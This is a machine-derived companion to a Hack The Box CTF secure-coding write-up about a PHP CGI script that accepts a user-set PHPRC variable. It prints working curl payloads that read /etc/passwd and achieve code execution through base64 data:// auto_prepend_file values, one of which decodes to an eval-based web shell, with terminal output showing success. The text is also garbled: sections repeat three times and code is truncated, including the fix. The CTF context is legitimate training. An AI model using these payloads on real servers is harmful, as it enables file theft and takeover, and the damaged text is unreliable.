# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BD418DAD766ADCEB`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: secure_coding/Lyra's Tavern - Easy/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/secure_coding/Lyra's%20Tavern%20-%20Easy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Lyra's Tavern 5th February 2025 Prepared By: Pyp Challenge Author(s): Pyp Difficulty: Easy

## Concept

Lyra's Tavern 5th February 2025 Prepared By: Pyp Challenge Author(s): Pyp Difficulty: Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Apache configuration understanding.
- Basic PHP code analysis.

## Tools

curl, file, docker

## Phases

### exploitation: Analyzing the source code and the report

Let us start with the provided Dockerfile: The report further states: Looking at the configuration file for Apache2: So let us look at the vulnerabilities:

Documented artifact:
COPY config/supervisord.conf /etc/supervisord.conf
COPY config/samba.conf /etc/samba/smb.conf
COPY config/apache2.conf /etc/apache2/apache2.conf
COPY config/cgi-bin.conf /etc/apache2/conf-available/cgi-bin.conf

**Expected:** Lyra's Tavern is a simple and adventurous place for the common day adventurer to rest and get some drinks while having entertainment. She recently released a system for adventurers to share their experiences in form of journals. However, there has been evidence of backdoor access on the server forcing her to isolate it for maintenace. She has trusted you with the source code to find and fix any vulnerability evident within the system.
...
[SNIPPED]

    Require local

[SNIPPED]
...
$phprc   = isset($_REQUEST['PHPRC']) ? $_REQUEST['PHPRC'] : null;
$data = isset($_REQUEST['data']) ? $_REQUEST['data'] : null;

if (!is_null($phprc) && !is_null($data)) {
[SNIPPED]
    putenv("PHPRC=" . $phprc);
    try{
        $cmd = "printf \"%b\" " . escapeshellarg($data);
        $cmd = $cmd . " | php /www/application/config.php";
        $output = shell_exec($cmd);
[SNIPED]
}}

### exploitation: Analyzing the source code and the report (command 2)

Let us start with the provided Dockerfile: The report further states: Looking at the configuration file for Apache2: So let us look at the vulnerabilities:

```php
$name,
    "year" => date("Y")
];

echo json_encode($response);
?>
```

**Expected:** Lyra's Tavern is a simple and adventurous place for the common day adventurer to rest and get some drinks while having entertainment. She recently released a system for adventurers to share their experiences in form of journals. However, there has been evidence of backdoor access on the server forcing her to isolate it for maintenace. She has trusted you with the source code to find and fix any vulnerability evident within the system.
...
[SNIPPED]

    Require local

[SNIPPED]
...
$phprc   = isset($_REQUEST['PHPRC']) ? $_REQUEST['PHPRC'] : null;
$data = isset($_REQUEST['data']) ? $_REQUEST['data'] : null;

if (!is_null($phprc) && !is_null($data)) {
[SNIPPED]
    putenv("PHPRC=" . $phprc);
    try{
        $cmd = "printf \"%b\" " . escapeshellarg($data);
        $cmd = $cmd . " | php /www/application/config.php";
        $output = shell_exec($cmd);
[SNIPED]
}}

### analysis: Arbitrary File Read

The vulnerability laid within the cgi file is one that allows you to specify the PHPRC variable. A custom PHPRC file is never a bad idea because there are cases when you need to run custom scripts exclusive from the server because they invoke dangerous functions that should not be available on the server. Notice that the check is limited to existing files and hence we need to specify an existing file. We do not have the ability to upload files, but that does not mean that we can not use existing

**Expected:** ╰─[:)] % curl 'localhost/cgi-bin/app.cgi?PHPRC=/dev/fd/0' --data "data=auto_prepend_file=/etc/passwd"                                                                                       

root:x:0:0:root:/root:/bin/bash
[SNIPPED]
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
[SNIPPED]
{&quot;name&quot;:&quot;Stranger&quot;,&quot;year&quot;:&quot;2025&quot;}

### exploitation: Fileless RCE

Now in the standard Juniper RCE article, the Juniper Firewall allowed the service to pass the PHP configuration environment variables to the PHP interpreter. This allowed the attacker to specify a custom PHP configuration file that would allow them to execute arbitrary code. By using the above logic, we can be able to achieve remote code execution by specifying another PHP configuration rule: We chain the 2 rules to achieve this: When the server reads the PHP configuration file, it will execute

```php
allow_url_include = 1 // This sets it to true
auto_prepend_file="data://text/plain;base64,PD9waHAgZXZhbCgkX1BPU1RbJ2MnXSk7Pz4=" // This process the executable PHP code and passes it to the interpreter
```

**Expected:** allow_url_include
...
php > $b64 = base64_encode(' /tmp/1"); ?>');
php > $data="data://text/plain;base64,$b64";
php > echo urlencode("allow_url_include=1\nauto_prepend_file=\"$data\"");
allow_url_include%3D1%0Aauto_prepend_file%3D%22data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD8gc2hlbGxfZXhlYygiaWQgPiAvdG1wLzEiKTsgPz4%3D%22

########### CURL
╰─[:)] % curl 'localhost/cgi-bin/app.cgi?PHPRC=/dev/fd/0' --data "data=allow_url_include%3D1%0Aauto_prepend_file%3D%22data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD8gc2hlbGxfZXhlYygiaWQgPiAvdG1wLzEiKTsgPz4%3D%22"

Deprecated: Directive &#039;allow_url_include&#039; is deprecated in Unknown on line 0
{&quot;name&quot;:&quot;Stranger&quot;,&quot;year&quot;:&quot;2025&quot;}
...
root@2309e8a13aed:/www/application# ls -la /tmp
total 12
drwxrwxrwt 1 root     root       2 Mar  6 15:32 .
drwxr-xr-x 1 root     root      24 Mar  6 15:14 ..
-rw-r--r-- 1 www-data www-data  54 Mar  6 15:32 1

### exploitation: Fileless RCE (command 2)

Now in the standard Juniper RCE article, the Juniper Firewall allowed the service to pass the PHP configuration environment variables to the PHP interpreter. This allowed the attacker to specify a custom PHP configuration file that would allow them to execute arbitrary code. By using the above logic, we can be able to achieve remote code execution by specifying another PHP configuration rule: We chain the 2 rules to achieve this: When the server reads the PHP configuration file, it will execute

```php
#!/usr/bin/env php-cgi
";
        echo htmlspecialchars($output);
        echo "";

    } catch (Exception $e){
        echo "Failed to execute PHP with PHPRC: " . htmlspecialchars($phprc);
    }
    exit;
}

echo "OK";
?>
```

**Expected:** allow_url_include
...
php > $b64 = base64_encode(' /tmp/1"); ?>');
php > $data="data://text/plain;base64,$b64";
php > echo urlencode("allow_url_include=1\nauto_prepend_file=\"$data\"");
allow_url_include%3D1%0Aauto_prepend_file%3D%22data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD8gc2hlbGxfZXhlYygiaWQgPiAvdG1wLzEiKTsgPz4%3D%22

########### CURL
╰─[:)] % curl 'localhost/cgi-bin/app.cgi?PHPRC=/dev/fd/0' --data "data=allow_url_include%3D1%0Aauto_prepend_file%3D%22data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD8gc2hlbGxfZXhlYygiaWQgPiAvdG1wLzEiKTsgPz4%3D%22"

Deprecated: Directive &#039;allow_url_include&#039; is deprecated in Unknown on line 0
{&quot;name&quot;:&quot;Stranger&quot;,&quot;year&quot;:&quot;2025&quot;}
...
root@2309e8a13aed:/www/application# ls -la /tmp
total 12
drwxrwxrwt 1 root     root       2 Mar  6 15:32 .
drwxr-xr-x 1 root     root      24 Mar  6 15:14 ..
-rw-r--r-- 1 www-data www-data  54 Mar  6 15:32 1

### exploitation: Fileless RCE (command 3)

Now in the standard Juniper RCE article, the Juniper Firewall allowed the service to pass the PHP configuration environment variables to the PHP interpreter. This allowed the attacker to specify a custom PHP configuration file that would allow them to execute arbitrary code. By using the above logic, we can be able to achieve remote code execution by specifying another PHP configuration rule: We chain the 2 rules to achieve this: When the server reads the PHP configuration file, it will execute

**Expected:** allow_url_include
...
php > $b64 = base64_encode(' /tmp/1"); ?>');
php > $data="data://text/plain;base64,$b64";
php > echo urlencode("allow_url_include=1\nauto_prepend_file=\"$data\"");
allow_url_include%3D1%0Aauto_prepend_file%3D%22data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD8gc2hlbGxfZXhlYygiaWQgPiAvdG1wLzEiKTsgPz4%3D%22

########### CURL
╰─[:)] % curl 'localhost/cgi-bin/app.cgi?PHPRC=/dev/fd/0' --data "data=allow_url_include%3D1%0Aauto_prepend_file%3D%22data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD8gc2hlbGxfZXhlYygiaWQgPiAvdG1wLzEiKTsgPz4%3D%22"

Deprecated: Directive &#039;allow_url_include&#039; is deprecated in Unknown on line 0
{&quot;name&quot;:&quot;Stranger&quot;,&quot;year&quot;:&quot;2025&quot;}
...
root@2309e8a13aed:/www/application# ls -la /tmp
total 12
drwxrwxrwt 1 root     root       2 Mar  6 15:32 .
drwxr-xr-x 1 root     root      24 Mar  6 15:14 ..
-rw-r--r-- 1 www-data www-data  54 Mar  6 15:32 1

### analysis: Fixing the vulnerabilities

The patch of the arbitrary file read & fileless RCE lies with the configuration file passed to it, we should ensure the directory for custom PHP configuration scripts is properly defined and no out of scope paths can be defined. We hence use a whitelist to purge ourselves of this minor error: With that done, we can go over the finally to run the checker script

```php
#!/usr/bin/env php-cgi
";
        echo htmlspecialchars($output);
        echo "";

    } catch (Exception $e){
        echo "Failed to execute PHP with PHPRC: " . htmlspecialchars($phprc);
    }
    exit;
}

echo "OK";
?>
```

### flag_recovery: Getting the flag

After all vulnerabilities are fixed, then getting the flag should be quite simple:

**Expected:** # Change your IP and PORT number
╰─[:)] % curl --http0.9  http://127.0.0.1:1337
[*] Running static analysis...
[+] Static analysis passed!
[*] Running dynamic analysis...
[*] Running stage 1 (Checking if endpoints are still working!) ...
[+] Stage 1 passed!
[*] Running stage 2 (Checking if the functionality still works)...
[+] Stage 2 passed!
[*] Running stage 3 (Checking if the vulnerabilities are still present)...
[+] Stage 3 passed!
[+] Here is your reward, ;) : HTB{...}

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `secure_coding/Lyra's Tavern - Easy/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/secure_coding/Lyra's%20Tavern%20-%20Easy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
